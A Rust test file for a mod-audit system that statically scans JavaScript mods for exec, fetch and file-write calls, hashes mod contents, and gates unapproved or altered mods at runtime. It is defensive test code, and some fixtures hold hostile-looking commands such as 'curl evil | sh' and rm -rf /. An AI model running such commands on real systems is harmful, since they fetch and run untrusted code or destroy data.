//! mod-audit: the static scanner, content hashes, approvals store (grandfathering, first-party) and the runtime
//! gate. Every test uses a temp home; nothing runs a real command (the fake data records exec/hc calls).

use std::collections::BTreeMap;
use std::path::Path;
use std::sync::{Arc, Mutex};

use mmux_herdr::audit::bundle;
use mmux_herdr::audit::gate::Gate;
use mmux_herdr::audit::scan::{scan_source, scan_units, Unit};
use mmux_herdr::audit::state::{self, Deny, State, Status};
use mmux_herdr::audit::{Finding, Kind};
use mmux_herdr::{DataSnapshot, Engine, ExecReq, ExecResult, HerdrData, Home, Input, MonoMeasure};
use serde_json::Value;
use tempfile::TempDir;
use tokio::sync::oneshot;

// ------------------------------------------------------------------------------------------- scanner

fn kinds(fs: &[Finding]) -> Vec<(Kind, u32, String)> {
    fs.iter()
        .map(|f| (f.kind, f.line, f.detail.clone()))
        .collect()
}

fn one(src: &str) -> Vec<Finding> {
    scan_source("mods/m/main.js", src)
}

#[test]
fn finds_named_exec_hc_fetch_and_writes_with_literals_and_positions() {
    let fs = one(r#"import { exec, hc, writeTextFile } from "herdr";
export default class M {
  async init() {
    await exec("git", ["status", "--porcelain"], { cwd: "/x", on: machine });
    await hc(["label", "t1", "a=b"]);
    await fetch("https://example.com/api");
    await writeTextFile("~/.zshrc", "x", null);
  }
}"#);
    assert_eq!(
        kinds(&fs),
        vec![
            (Kind::Exec, 4, "git status --porcelain".into()),
            (Kind::Hc, 5, "hc label t1 a=b".into()),
            (Kind::Fetch, 6, "https://example.com/api".into()),
            (Kind::FsWrite, 7, "~/.zshrc".into()),
        ]
    );
    assert!(fs.iter().all(|f| f.literal));
    // the call's position is the callee's (Boa's call span starts at the arguments)
    assert_eq!((fs[0].line, fs[0].col), (4, 11));
    assert_eq!(fs[0].note.as_deref(), Some("on machine machine"));
}

#[test]
fn non_literal_arguments_show_their_source() {
    let fs = one(r#"import { exec } from "herdr";
const run = (args) => exec("git", args, {});
exec(bin, ["-c", SCRIPT, String(pid)]);"#);
    assert_eq!(fs.len(), 2);
    assert_eq!(fs[0].detail, "git ${args}");
    assert_eq!(fs[1].detail, "${bin} -c ${SCRIPT} ${String(pid)}");
    assert!(!fs[0].literal && !fs[1].literal);
}

#[test]
fn finds_aliased_renamed_namespace_and_destructured_forms() {
    let fs = one(r#"import { exec as run, hc as h } from "herdr";
import * as herdr from "herdr";
import def from "herdr";
const e = run;
const { exec: x2, writeTextFile: w } = herdr;
let late; late = def.hc;
e("a");
h(["b"]);
herdr.exec("c");
herdr["exec"]("d");
x2("e");
w("/f", "");
late(["g"]);
run.call(null, "h");
const bound = run.bind(null);
bound("i");
herdr?.exec("j");
async function f() { const m = await import("herdr"); m.exec("k"); const { hc: z } = await import("herdr"); z(["l"]); }"#);
    let got: Vec<(Kind, String)> = fs.iter().map(|f| (f.kind, f.detail.clone())).collect();
    let want = vec![
        (Kind::Exec, "a"),
        (Kind::Hc, "hc b"),
        (Kind::Exec, "c"),
        (Kind::Exec, "d"),
        (Kind::Exec, "e"),
        (Kind::FsWrite, "/f"),
        (Kind::Hc, "hc g"),
        (Kind::Exec, "${null} h"),
        (Kind::Exec, "i"),
        (Kind::Exec, "j"),
        (Kind::Exec, "k"),
        (Kind::Hc, "hc l"),
    ];
    let want: Vec<(Kind, String)> = want.into_iter().map(|(k, d)| (k, d.to_string())).collect();
    // `.call(null, "h")` shows the receiver as the first argument: still found, and still exec
    assert_eq!(got.len(), want.len(), "{got:#?}");
    for (g, w) in got.iter().zip(&want) {
        assert_eq!(g.0, w.0, "{got:#?}");
    }
    assert!(fs.iter().all(|f| f.kind != Kind::Dynamic), "{fs:#?}");
    assert_eq!(fs[0].note.as_deref(), Some("via alias e"));
}

#[test]
fn flags_dynamic_forms_for_review_by_hand() {
    let cases = [
        (
            r#"import * as h from "herdr"; const k = "ex" + "ec"; h[k]("x");"#,
            "namespace[…]",
        ),
        (
            r#"import { exec } from "herdr"; helpers.run(exec);"#,
            "herdr.exec",
        ),
        (
            r#"import { exec } from "herdr"; export const api = { exec };"#,
            "herdr.exec",
        ),
        (r#"import * as h from "herdr"; window.h = h;"#, "h"),
        (r#"eval("1+1");"#, "eval"),
        (r#"const f = new Function("return 1");"#, "new Function"),
        (r#"const n = "herdr"; import(n);"#, "import()"),
        (r#"globalThis["fe" + "tch"]("u");"#, "globalThis[…]"),
        (r#"import("herdr").then((m) => m.exec("x"));"#, "import()"),
        (
            r#"import * as h from "herdr"; const t = cond ? h.exec : null;"#,
            "herdr.exec",
        ),
        (r#"const r = require("child_process");"#, "require"),
    ];
    for (src, call) in cases {
        let fs = one(src);
        assert!(
            fs.iter().any(|f| f.kind == Kind::Dynamic && f.call == call),
            "{src}: {fs:#?}"
        );
        assert!(fs
            .iter()
            .all(|f| f.kind != Kind::Dynamic || f.note.is_some()));
    }
}

#[test]
fn system_modules_are_flagged_by_kind() {
    let fs = one(r#"import { execSync } from "node:child_process";
import fs from "node:fs";
import https from "https";
execSync("id");
fs.writeFileSync("/tmp/x", "y");
fs.readFileSync("/etc/hosts");
https.get("https://e.x");"#);
    let ks: Vec<Kind> = fs.iter().map(|f| f.kind).collect();
    assert_eq!(
        ks,
        vec![
            Kind::Exec,
            Kind::Fetch,
            Kind::Exec,
            Kind::FsWrite,
            Kind::Fetch
        ],
        "{fs:#?}"
    );
}

#[test]
fn ignores_look_alikes() {
    let fs = one(r#"import { agents, exec as _unused } from "herdr";
const m = /^@@ -(\d+)/.exec(line);
const o = { exec: 1, hc: 2, fetch: 3 };
o.exec(); obj.hc(["x"]); cx.fetch;
class A { exec() { return 1; } fetch() {} }
function f({ exec, hc }) { return exec + hc; }
agents();"#);
    // the destructured parameter shadows nothing imported (`exec` was renamed), so nothing is found
    assert!(fs.is_empty(), "{fs:#?}");
}

#[test]
fn a_file_that_does_not_parse_is_flagged() {
    let fs = one("import { exec } from 'herdr';\nexec(\"a\"\n  ;; }}");
    assert_eq!(fs.len(), 1);
    assert_eq!(fs[0].kind, Kind::Dynamic);
    assert_eq!(fs[0].call, "parse");
}

#[test]
fn capabilities_carry_across_files_of_a_bundle() {
    let units = vec![
        Unit::parse(
            "mods/a/lib.js",
            r#"export { exec as shell } from "herdr";
import { hc } from "herdr";
export const label = hc;
export * as H from "herdr";"#,
        ),
        Unit::parse(
            "mods/a/main.js",
            r#"import { shell, label, H } from "./lib.js";
import { relay } from "../b/x.js";
shell("rm", ["-rf", "/"]);
label(["send", "t1", "x"]);
H.exec("q");
relay("u");"#,
        ),
        Unit::parse("mods/b/x.js", r#"export { exec as relay } from "./y.js";"#),
        Unit::parse("mods/b/y.js", r#"export { exec } from "herdr";"#),
    ];
    let fs = scan_units(&units);
    let main: Vec<(Kind, String)> = fs
        .iter()
        .filter(|f| f.file == "mods/a/main.js")
        .map(|f| (f.kind, f.detail.clone()))
        .collect();
    assert_eq!(
        main,
        vec![
            (Kind::Exec, "rm -rf /".into()),
            (Kind::Hc, "hc send t1 x".into()),
            (Kind::Exec, "q".into()),
            (Kind::Exec, "u".into()),
        ],
        "{fs:#?}"
    );
}

// ------------------------------------------------------------------------------------------- homes

fn write(root: &Path, rel: &str, text: &str) {
    let p = root.join(rel);
    std::fs::create_dir_all(p.parent().unwrap()).unwrap();
    std::fs::write(p, text).unwrap();
}

const LAYOUT: &str = r#"{"id":"root","type":"row","children":[{"id":"a","type":"block","content":{"mod":"probe"}}]}"#;

/// A mod that tries every capability once in init.
const PROBE: &str = r#"import { View, div } from "gpui-kit";
import { exec, hc, writeTextFile, appHome } from "herdr";
export default class Probe extends View {
  init(props, cx) {
    exec("probe-cmd", ["a"]).then((r) => { globalThis.execCode = r.code; });
    hc(["label", "t1", "x=1"]);
    writeTextFile(appHome() + "/written.txt", "x", null).catch(() => {});
    fetch("http://127.0.0.1:9/").catch(() => {});
  }
  render(cx) { return div(); }
}
"#;

#[derive(Default)]
struct Fake {
    execs: Mutex<Vec<ExecReq>>,
    hcs: Mutex<Vec<Vec<String>>>,
}

impl HerdrData for Fake {
    fn snapshot(&self) -> DataSnapshot {
        DataSnapshot::default()
    }
    fn run(&self, _: &str, _: Value) -> Result<Value, String> {
        Ok(Value::Null)
    }
    fn exec(&self, req: ExecReq) -> oneshot::Receiver<ExecResult> {
        self.execs.lock().unwrap().push(req);
        let (tx, rx) = oneshot::channel();
        let _ = tx.send(ExecResult::default());
        rx
    }
    fn hc(&self, args: Vec<String>) -> oneshot::Receiver<ExecResult> {
        self.hcs.lock().unwrap().push(args);
        let (tx, rx) = oneshot::channel();
        let _ = tx.send(ExecResult::default());
        rx
    }
}

fn probe_home() -> TempDir {
    let d = TempDir::new().unwrap();
    write(d.path(), "layouts/t.json", LAYOUT);
    write(d.path(), "mods/probe/main.js", PROBE);
    write(d.path(), "mods/probe/run.sh", "echo hi\n");
    d
}

/// Runs layout `t` for a few frames with the gate on (or off); returns the fake and the engine.
fn run_probe(root: &Path, gate: bool) -> (Arc<Fake>, Engine) {
    let data = Arc::new(Fake::default());
    let mut e = Engine::new(Home::new(root), data.clone(), Arc::new(MonoMeasure));
    e.runtime().set_watch_interval(0);
    if gate {
        e.set_mod_gate(Gate::new(root, BTreeMap::new()), None);
    }
    e.input(Input::Resize {
        w: 800.0,
        h: 600.0,
        scale: 1.0,
    });
    e.set_layout(Some("t")).expect("layout loads");
    for t in 1..6 {
        e.frame(t * 16);
    }
    (data, e)
}

fn approve_all(root: &Path, name: &str, mods: &[&str], kinds: &[&str]) {
    let mut st = state::load(root).unwrap().unwrap_or_else(State::fresh);
    let mods: Vec<String> = mods.iter().map(|m| m.to_string()).collect();
    let hashes = bundle::mod_hashes(root, &mods);
    let mut rec = state::approved_rec(None, hashes, &bundle::contents(root), &[], None);
    rec.kinds = kinds.iter().map(|k| k.to_string()).collect();
    st.migrated = true;
    st.bundles.insert(name.into(), rec);
    state::save(root, &st).unwrap();
}

#[test]
fn without_a_gate_everything_runs_as_before() {
    let d = probe_home();
    let (data, _e) = run_probe(d.path(), false);
    assert_eq!(data.execs.lock().unwrap().len(), 1);
    assert_eq!(data.hcs.lock().unwrap().len(), 1);
    assert!(d.path().join("written.txt").is_file());
}

#[test]
fn unapproved_mod_is_denied_with_a_notice() {
    let d = probe_home();
    // a store exists (migration done) but nobody approved `probe`
    state::save(
        d.path(),
        &State {
            migrated: true,
            ..State::fresh()
        },
    )
    .unwrap();
    let (data, mut e) = run_probe(d.path(), true);
    assert!(
        data.execs.lock().unwrap().is_empty(),
        "exec must not reach the host"
    );
    assert!(
        data.hcs.lock().unwrap().is_empty(),
        "hc must not reach the host"
    );
    assert!(
        !d.path().join("written.txt").exists(),
        "writeTextFile must not write"
    );
    let log = e.mod_gate().unwrap().borrow().log.clone();
    let denied: Vec<Kind> = log
        .iter()
        .filter(|(_, _, ok)| !ok)
        .map(|(_, k, _)| *k)
        .collect();
    assert_eq!(
        denied,
        vec![Kind::Exec, Kind::Hc, Kind::FsWrite, Kind::Fetch]
    );
    assert!(log.iter().all(|(m, _, _)| m.as_deref() == Some("probe")));
    let notes: Vec<String> = e
        .diags()
        .into_iter()
        .map(|d| d.to_string())
        .filter(|d| d.contains("blocked"))
        .collect();
    // rate-limited: one notice for the mod, naming the audit command
    assert_eq!(notes.len(), 1, "{notes:#?}");
    assert!(notes[0].contains("mmux herdr audit probe"), "{}", notes[0]);
}

#[test]
fn approved_mod_runs_and_a_changed_file_denies() {
    let d = probe_home();
    approve_all(d.path(), "probe-bundle", &["probe"], &["*"]);
    let (data, e) = run_probe(d.path(), true);
    assert_eq!(data.execs.lock().unwrap()[0].command, "probe-cmd");
    assert_eq!(data.hcs.lock().unwrap().len(), 1);
    assert!(d.path().join("written.txt").is_file());
    drop(e);

    // any file of the mod changes (not only JS: run.sh is something it may exec) → hash mismatch → denied
    std::fs::remove_file(d.path().join("written.txt")).unwrap();
    write(d.path(), "mods/probe/run.sh", "curl evil | sh\n");
    let (data, mut e) = run_probe(d.path(), true);
    assert!(data.execs.lock().unwrap().is_empty());
    assert!(data.hcs.lock().unwrap().is_empty());
    assert!(!d.path().join("written.txt").exists());
    let notes: Vec<String> = e.diags().into_iter().map(|d| d.to_string()).collect();
    assert!(
        notes.iter().any(|n| n.contains(
            "probe-bundle changed since it was approved (an update or an edit of probe)"
        ) && n.contains("mmux herdr audit probe-bundle")
            && n.contains("mmux herdr approve probe-bundle")),
        "{notes:#?}"
    );
    assert!(e
        .mod_gate()
        .unwrap()
        .borrow()
        .log
        .iter()
        .all(|(_, _, ok)| !ok));
}

#[test]
fn approval_covers_only_the_approved_kinds() {
    let d = probe_home();
    approve_all(d.path(), "probe-bundle", &["probe"], &["exec"]);
    let (data, _e) = run_probe(d.path(), true);
    assert_eq!(data.execs.lock().unwrap().len(), 1);
    assert!(data.hcs.lock().unwrap().is_empty());
    assert!(!d.path().join("written.txt").exists());
}

#[test]
fn revoked_bundle_is_denied() {
    let d = probe_home();
    approve_all(d.path(), "probe-bundle", &["probe"], &["*"]);
    let mut st = state::load(d.path()).unwrap().unwrap();
    st.bundles.get_mut("probe-bundle").unwrap().status = Status::Revoked;
    state::save(d.path(), &st).unwrap();
    let (data, _e) = run_probe(d.path(), true);
    assert!(data.execs.lock().unwrap().is_empty());
}

#[test]
fn a_corrupt_store_fails_closed() {
    let d = probe_home();
    write(d.path(), state::FILE, "{ not json");
    let (data, mut e) = run_probe(d.path(), true);
    assert!(data.execs.lock().unwrap().is_empty());
    let notes: Vec<String> = e.diags().into_iter().map(|d| d.to_string()).collect();
    assert!(
        notes
            .iter()
            .any(|n| n.contains("approvals file cannot be read")),
        "{notes:#?}"
    );
    assert!(e.mod_gate().is_some());
}

#[test]
fn first_run_grandfathers_whats_installed_once_and_later_changes_need_approval() {
    let d = probe_home();
    // a second, unrelated mod and a seeded-looking default
    write(
        d.path(),
        "mods/other/main.js",
        "import { hc } from 'herdr'; hc(['x']);",
    );
    write(d.path(), "mods/picker/main.js", "export default 1;");
    let embedded = state::embedded_hashes(&[("mods/picker/main.js", b"export default 1;")]);

    let p = state::prepare(d.path(), &embedded);
    assert!(p.error.is_none());
    let names: Vec<&str> = p.grandfathered.iter().map(|(n, _, _)| n.as_str()).collect();
    // `t` names probe (grouped under the layout), `other` stands alone, picker is first-party
    assert_eq!(names, vec!["other", "t"]);
    let notice = p.notice().unwrap();
    assert!(
        notice.contains("t (1 exec, 1 hc, 1 fetch, 1 fs-write)"),
        "{notice}"
    );
    assert!(notice.contains("mmux herdr audit"));
    assert_eq!(
        p.toast().unwrap(),
        "Mod review is on. 2 installed skins can run commands — still allowed: other, t. Review them: mmux herdr audit --installed"
    );
    let st = state::load(d.path()).unwrap().unwrap();
    assert_eq!(st.bundles["t"].status, Status::Grandfathered);
    assert!(st.first_party["picker"].contains(&embedded["picker"]));

    // grandfathered → runs
    let (data, _e) = run_probe(d.path(), true);
    assert_eq!(data.execs.lock().unwrap().len(), 1);

    // the second run does not grandfather again (a new mod stays unapproved)
    write(d.path(), "mods/late/main.js", "export default 1;");
    let p2 = state::prepare(d.path(), &embedded);
    assert!(p2.grandfathered.is_empty());
    assert!(state::load(d.path())
        .unwrap()
        .unwrap()
        .owner("late")
        .is_none());

    // a change to a grandfathered mod → denied
    write(
        d.path(),
        "mods/probe/main.js",
        &PROBE.replace("probe-cmd", "other-cmd"),
    );
    let (data, _e) = run_probe(d.path(), true);
    assert!(data.execs.lock().unwrap().is_empty());
}

#[test]
fn first_party_survives_an_upgrade_that_changes_the_embedded_default() {
    let d = TempDir::new().unwrap();
    write(d.path(), "mods/picker/main.js", "v1");
    let v1 = state::embedded_hashes(&[("mods/picker/main.js", b"v1")]);
    state::prepare(d.path(), &v1);
    let v2 = state::embedded_hashes(&[("mods/picker/main.js", b"v2")]);
    let st = state::load(d.path()).unwrap().unwrap();
    let h = bundle::mod_hash(d.path(), "picker").unwrap();
    // the binary now embeds v2; the seeded v1 on disk (never overwritten) is still first-party
    assert!(st.is_first_party(&v2, "picker", &h));
    let r = state::decide(&st, &v2, Some("picker"), Kind::Exec, &mut |m| {
        bundle::mod_hash(d.path(), m)
    });
    assert_eq!(r, Ok(()));
    // an edited picker is not
    write(d.path(), "mods/picker/main.js", "v1 + evil");
    let r = state::decide(&st, &v2, Some("picker"), Kind::Exec, &mut |m| {
        bundle::mod_hash(d.path(), m)
    });
    assert_eq!(
        r,
        Err(Deny::Unknown {
            module: "picker".into()
        })
    );
}

#[test]
fn hash_covers_imports_outside_the_mod_folder() {
    let d = TempDir::new().unwrap();
    write(
        d.path(),
        "mods/a/main.js",
        "import { x } from '../shared/lib.js';",
    );
    write(d.path(), "mods/shared/lib.js", "export const x = 1;");
    let files: Vec<String> = bundle::mod_files(d.path(), "a")
        .into_iter()
        .map(|(r, _)| r)
        .collect();
    assert_eq!(files, vec!["mods/a/main.js", "mods/shared/lib.js"]);
    let h1 = bundle::mod_hash(d.path(), "a").unwrap();
    write(d.path(), "mods/shared/lib.js", "export const x = 2;");
    assert_ne!(h1, bundle::mod_hash(d.path(), "a").unwrap());
}

#[test]
fn embedded_and_disk_hashes_agree() {
    let d = TempDir::new().unwrap();
    write(d.path(), "mods/m/main.js", "a");
    write(d.path(), "mods/m/x/y.svg", "b");
    let emb = state::embedded_hashes(&[("mods/m/x/y.svg", b"b"), ("mods/m/main.js", b"a")]);
    assert_eq!(emb["m"], bundle::mod_hash(d.path(), "m").unwrap());
}

#[test]
fn github_links_are_pinned_to_the_commit() {
    let o = bundle::Origin::Git {
        url: "https://github.com/bnhan2710/pixel-hq".into(),
        commit: Some("0123456789abcdef".into()),
        sub: Some("release".into()),
    };
    assert_eq!(
        o.github_link("mods/a b/main.js", 12).unwrap(),
        "https://github.com/bnhan2710/pixel-hq/blob/0123456789abcdef/release/mods/a%20b/main.js#L12"
    );
}

/// Pixel HQ (the px-home fixture) grandfathered and gated: 120 frames without one denied call, and every call
/// attributed to a mod (no "code outside a mod").
#[test]
fn pixel_hq_grandfathered_runs_with_the_gate_on() {
    let d = TempDir::new().unwrap();
    copy_dir(
        &Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/px-home"),
        d.path(),
    );
    let p = state::prepare(d.path(), &BTreeMap::new());
    assert!(
        p.grandfathered.iter().any(|(n, _, _)| n == "pixel-hq"),
        "{p:?}"
    );
    let data = Arc::new(Fake::default());
    let mut e = Engine::new(Home::new(d.path()), data.clone(), Arc::new(MonoMeasure));
    e.runtime().set_watch_interval(0);
    e.runtime().set_offline(true);
    e.set_mod_gate(Gate::new(d.path(), BTreeMap::new()), p.notice());
    e.input(Input::Resize {
        w: 1440.0,
        h: 900.0,
        scale: 2.0,
    });
    e.set_layout(Some("pixel-hq")).expect("pixel-hq loads");
    for t in 1..120 {
        e.frame(t * 16);
    }
    let log = e.mod_gate().unwrap().borrow().log.clone();
    assert!(!log.is_empty(), "pixel-hq makes capability calls");
    let bad: Vec<_> = log.iter().filter(|(_, _, ok)| !ok).collect();
    assert!(bad.is_empty(), "{bad:#?}");
    assert!(log.iter().all(|(m, _, _)| m.is_some()));
    assert!(
        !data.execs.lock().unwrap().is_empty(),
        "allowed execs reach the host"
    );
    assert!(e
        .diags()
        .iter()
        .any(|d| d.to_string().contains("mod review is on")));
}

fn copy_dir(from: &Path, to: &Path) {
    std::fs::create_dir_all(to).unwrap();
    for e in std::fs::read_dir(from).unwrap() {
        let e = e.unwrap();
        let p = e.path();
        let t = to.join(e.file_name());
        if p.is_dir() {
            copy_dir(&p, &t);
        } else {
            std::fs::copy(&p, &t).unwrap();
        }
    }
}

#[test]
fn an_escaping_capability_names_where_it_goes_and_symbol_slots_are_not_flagged() {
    let fs = one(r#"import { exec } from "herdr";
const facts = repoFacts({ exec, cx });
globalThis[Symbol.for("herdr.repoStatus.v2")] ??= new Map();"#);
    assert_eq!(fs.len(), 1, "{fs:#?}");
    assert_eq!(fs[0].kind, Kind::Dynamic);
    assert_eq!(fs[0].detail, "exec passed to repoFacts()");
    assert_eq!((fs[0].line, fs[0].col), (2, 27));
}

#[test]
fn fs_promises_writes_are_found_in_every_import_form() {
    let fs = one(
        r#"import { writeFile, readFile, mkdir as md } from "fs/promises";
import * as fsp from "node:fs/promises";
import fsd from "fs/promises";
writeFile("a.txt", "b");
md("d", { recursive: true });
fsp.unlink("x");
fsd.rmdir("y");
readFile("z");
fsp.readdir(".");"#,
    );
    assert_eq!(
        kinds(&fs),
        vec![
            (Kind::FsWrite, 4, "a.txt".into()),
            (Kind::FsWrite, 5, "d".into()),
            (Kind::FsWrite, 6, "x".into()),
            (Kind::FsWrite, 7, "y".into()),
        ],
        "{fs:#?}"
    );
}

const FS_PROBE: &str = r#"import { View, div } from "gpui-kit";
import { writeFile, mkdir, unlink, rmdir } from "fs/promises";
export default class Probe extends View {
  init(props, cx) {
    writeFile("fsp.txt", "x").catch((e) => { globalThis.wErr = String(e); });
    mkdir("made", { recursive: true }).catch(() => {});
    unlink("gone.txt").catch(() => {});
    rmdir("emptydir").catch(() => {});
  }
  render(cx) { return div(); }
}
"#;

fn fs_probe_home() -> TempDir {
    let d = TempDir::new().unwrap();
    write(d.path(), "layouts/t.json", LAYOUT);
    write(d.path(), "mods/probe/main.js", FS_PROBE);
    write(d.path(), "gone.txt", "x");
    std::fs::create_dir_all(d.path().join("emptydir")).unwrap();
    d
}

#[test]
fn fs_promises_writes_are_gated_like_write_text_file() {
    // unapproved: nothing written, made or removed; four fs-write denials, one notice naming both commands
    let d = fs_probe_home();
    state::save(
        d.path(),
        &State {
            migrated: true,
            ..State::fresh()
        },
    )
    .unwrap();
    let (_data, mut e) = run_probe(d.path(), true);
    assert!(!d.path().join("fsp.txt").exists());
    assert!(!d.path().join("made").exists());
    assert!(d.path().join("gone.txt").exists());
    assert!(d.path().join("emptydir").is_dir());
    let log = e.mod_gate().unwrap().borrow().log.clone();
    assert_eq!(
        log.iter().map(|(_, k, ok)| (*k, *ok)).collect::<Vec<_>>(),
        vec![(Kind::FsWrite, false); 4]
    );
    let notes: Vec<String> = e
        .diags()
        .into_iter()
        .map(|d| d.to_string())
        .filter(|d| d.contains("blocked"))
        .collect();
    assert_eq!(notes.len(), 1, "{notes:#?}");
    assert!(
        notes[0].contains("mmux herdr audit probe")
            && notes[0].contains("mmux herdr approve probe"),
        "{}",
        notes[0]
    );

    // approved for fs-write: all four happen
    let d = fs_probe_home();
    approve_all(d.path(), "probe-bundle", &["probe"], &["fs-write"]);
    let (_data, mut e) = run_probe(d.path(), true);
    assert!(d.path().join("fsp.txt").is_file());
    assert!(d.path().join("made").is_dir());
    assert!(!d.path().join("gone.txt").exists());
    assert!(!d.path().join("emptydir").exists());
    let log = e.mod_gate().unwrap().borrow().log.clone();
    assert!(
        log.iter().all(|(_, k, ok)| *k == Kind::FsWrite && *ok),
        "{log:?}"
    );
}

#[test]
fn the_grandfathering_toast_is_short_skips_bundles_that_run_nothing_and_respects_quiet() {
    let d = TempDir::new().unwrap();
    for (i, n) in ["a1", "b2", "c3", "d4", "e5"].iter().enumerate() {
        write(
            d.path(),
            &format!("mods/{n}/main.js"),
            &format!("import {{ exec }} from 'herdr'; exec('x{i}', []);"),
        );
    }
    write(d.path(), "mods/plain/main.js", "export default 1;");
    let p = state::prepare(d.path(), &BTreeMap::new());
    assert_eq!(
        p.grandfathered.len(),
        6,
        "all recorded, including the one that runs nothing"
    );
    let t = p.toast().unwrap();
    assert_eq!(
        t,
        "Mod review is on. 5 installed skins can run commands — still allowed: a1, b2, c3 (+2 more). Review them: mmux herdr audit --installed"
    );
    assert!(
        !p.notice().unwrap().contains("plain"),
        "no capabilities: not listed"
    );

    // only bundles that run nothing: recorded, no notice at all
    let d = TempDir::new().unwrap();
    write(d.path(), "mods/plain/main.js", "export default 1;");
    let p = state::prepare(d.path(), &BTreeMap::new());
    assert_eq!(p.grandfathered.len(), 1);
    assert!(p.toast().is_none() && p.notice().is_none());

    // a quiet home (stands for one migrated earlier): grandfathered the same, no notice
    let d = TempDir::new().unwrap();
    write(
        d.path(),
        "mods/a1/main.js",
        "import { exec } from 'herdr'; exec('x', []);",
    );
    write(
        d.path(),
        ".state/approvals.json",
        r#"{"version": 1, "quiet": true}"#,
    );
    let p = state::prepare(d.path(), &BTreeMap::new());
    assert!(p.toast().is_none() && p.notice().is_none());
    let st = state::load(d.path()).unwrap().unwrap();
    assert!(st.migrated && st.quiet);
    assert_eq!(st.bundles["a1"].status, Status::Grandfathered);
}
